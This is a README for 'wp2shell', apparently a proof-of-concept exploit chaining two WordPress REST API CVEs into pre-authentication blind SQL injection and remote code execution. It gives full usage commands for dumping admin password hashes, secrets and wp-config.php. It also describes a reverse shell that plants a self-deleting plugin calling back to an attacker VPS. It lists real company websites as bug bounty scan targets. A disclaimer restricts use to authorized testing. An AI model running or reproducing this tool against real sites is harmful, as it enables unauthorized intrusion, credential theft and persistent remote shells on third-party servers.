# wp2shell PoC

The first ever poc of the pre-auth timing-based SQL injection PoC for the WordPress REST API batch-route confusion chain ([CVE-2026-63030](https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-ff9f-jf42-662q) + [CVE-2026-60137](https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-fpp7-x2x2-2mjf))

Achieved command execution, without just trying to crack the admins password.

**Affected:** WordPress 6.9.0–6.9.4 and 7.0.0–7.0.1. Fixed in 6.9.5 and 7.0.2.

## Usage

```bash
# single target detection
python3 poc.py https://target.example -c "id"

# binary-blind SQL scalar read
python3 poc.py https://target.example 'SELECT DATABASE()'

# reverse shell (primary mode) with auto-listener
python3 poc.py https://target.example --lhost VPS_IP --auto-listen

# reverse shell with manual TLS listener (e.g. openssl s_server)
python3 poc.py https://target.example --lhost VPS_IP --lport 8443

# blind SQLi dump (wp_users admin hashes, wp_options secrets, wp-config.php)
python3 poc.py https://target.example --dump
python3 poc.py https://target.example --dump --table custom --cols id,name --where "active=1"

# batch detection across a targets list (no exploitation)
python3 poc.py -l /home/e/Desktop/01_Projects/hackingagent/logs/wordpress_bounty_targets.txt
python3 poc.py -l targets.txt --out wp2shell_scan.json --scope-file scope.json --engagement-slug myprogram
```

The targets file may contain blank lines and full-line `#` comments. A `#`
comment becomes the section label for every URL that follows it, e.g.:

```
# arbonia (Intigriti)
https://www.invado.pl

# citymesh / EDPnet (Intigriti)
https://www.citymesh.com
```

Batch mode (`-l/--targets-file`) runs the timing calibration against every
URL. It sends active SQL timing probes (e.g. `SELECT IF(cond, SLEEP(n), 0)`)
to confirm exploitability, but **does not escalate to RCE** and never
creates an administrator account. Any vulnerable target is reported and can
then be re-run with the single-target reverse-shell or `-c COMMAND` form
after explicit, per-target authorization.

### Reverse shell mode

Default single-target behavior is now reverse-shell-primary. The callback
uploads a one-shot plugin that backgrounds a TLS-wrapped PTY shell to
`--lhost:--lport`, returns a marker, then self-deactivates and deletes
itself from the target.

With `--auto-listen` the PoC:

1. generates a self-signed cert in `/tmp`,
2. spawns `openssl s_server` on the listener port,
3. verifies the listener is reachable before escalation,
4. uploads the plugin,
5. on Ctrl-C stops the listener and deletes the cert/key.

`--lport` defaults to `443`. The TLS payload is a python3 one-liner; pass
`--fallback-bash` to use a bash `/dev/tcp` payload instead (requires your
own plaintext listener, e.g. `nc -lvnp PORT`).

**Warning:** the detached shell process survives plugin self-destruct. You
must terminate it manually after the engagement.

### Scope

`--scope-file` points to a `scope.json` (hackingagent format, nested under
`scope`). Out-of-scope URLs are skipped with a warning; exit code is `3` if
every target is out of scope.

## Docker

Build:

```bash
docker build -f Dockerfile.wp2shell -t wp2shell-poc:latest .
```

Detect:

```bash
docker run --rm \
  -v "$PWD/targets.txt:/app/targets.txt:ro" \
  -v "$PWD/out:/app/out" \
  wp2shell-poc:latest \
  -l /app/targets.txt --out /app/out/scan.json --scope-file /app/scope.json
```

Reverse shell with `--auto-listen` from inside a container is not
recommended because the listener address must be reachable from the target
(a container NAT address usually is not). Run `poc.py` directly on a VPS for
escalation, or map a high port and use `--lport` with an explicit DNAT.

Low ports inside the container (e.g. `--lport 443`) require root or
`--cap-add NET_BIND_SERVICE`; prefer a high port or run the listener
externally.

## Exit codes

Single target:

- `0` vulnerable and escalation succeeded
- `1` not vulnerable or escalation / listener failure
- `2` usage error
- `3` target out of scope

Batch (`-l`):

- `0` at least one target is vulnerable
- `1` no targets vulnerable (or interrupted with no vuln found yet)
- `2` every target errored / no usable URLs
- `3` every target out of scope

## Migration note

Earlier versions used `-c COMMAND` as the default single-target escalation.
The upgraded PoC is reverse-shell-primary; pass `-c COMMAND` explicitly to
keep the old command-run behavior.

**Research:** [Searchlight Cyber](https://slcyber.io/research-center/wp2shell-pre-authentication-rce-in-wordpress-core) · [Aikido](https://www.aikido.dev/blog/unauthenticated-rce-in-wordpress-wp2shell) · [Aikido Intel](https://intel.aikido.dev/cve/AIKIDO-2026-696183) · [WordPress](https://wordpress.org/news/2026/07/wordpress-7-0-2-release/)

> **Disclaimer:** This proof of concept is provided solely for authorized educational, security research, and incident response purposes; meaning, use it only on systems you own or have explicit permission to test.
